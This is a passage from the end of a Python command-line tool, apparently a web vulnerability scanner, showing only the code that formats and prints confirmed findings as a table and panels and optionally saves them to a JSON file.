        console.print("[dim]Absence of proof is not proof of absence — coverage is limited to the "
                      "built-in payload set.[/dim]")
        return
    table = Table("Vulnerability", "Param", "Payload", "Proof", "Severity")
    sev_color = {"CRITICAL": "bold red", "HIGH": "red", "MEDIUM": "yellow"}
    for f in findings:
        table.add_row(
            f"[red]{f.vuln}[/red]", f.parameter, f.payload[:60],
            f.proof[:90], f"[{sev_color.get(f.severity,'white')}]{f.severity}[/{sev_color.get(f.severity,'white')}]",
        )
    console.print("\n[bold]Confirmed vulnerabilities (evidence-backed)[/bold]")
    console.print(table)
    for f in findings:
        from rich.markup import escape
        console.print(Panel(
            f"[bold red]{escape(f.vuln)}[/bold red] on parameter [bold]{escape(f.parameter)}[/bold]\n"
            f"Payload: [cyan]{escape(f.payload)}[/cyan]\n"
            f"Proof ({escape(f.proof_type)}): [green]{escape(f.proof)}[/green]\n"
            + (f"Context: {escape(f.extra['snippet'])}" if "snippet" in f.extra else ""),
            title="PROOF", border_style="red",
        ))
    if json_output:
        with open(json_output, "w", encoding="utf-8") as fh:
            json.dump([f.__dict__ for f in findings], fh, indent=2, ensure_ascii=False)
        console.print(f"[dim]Findings written to {json_output}[/dim]")


if __name__ == "__main__":
    app()
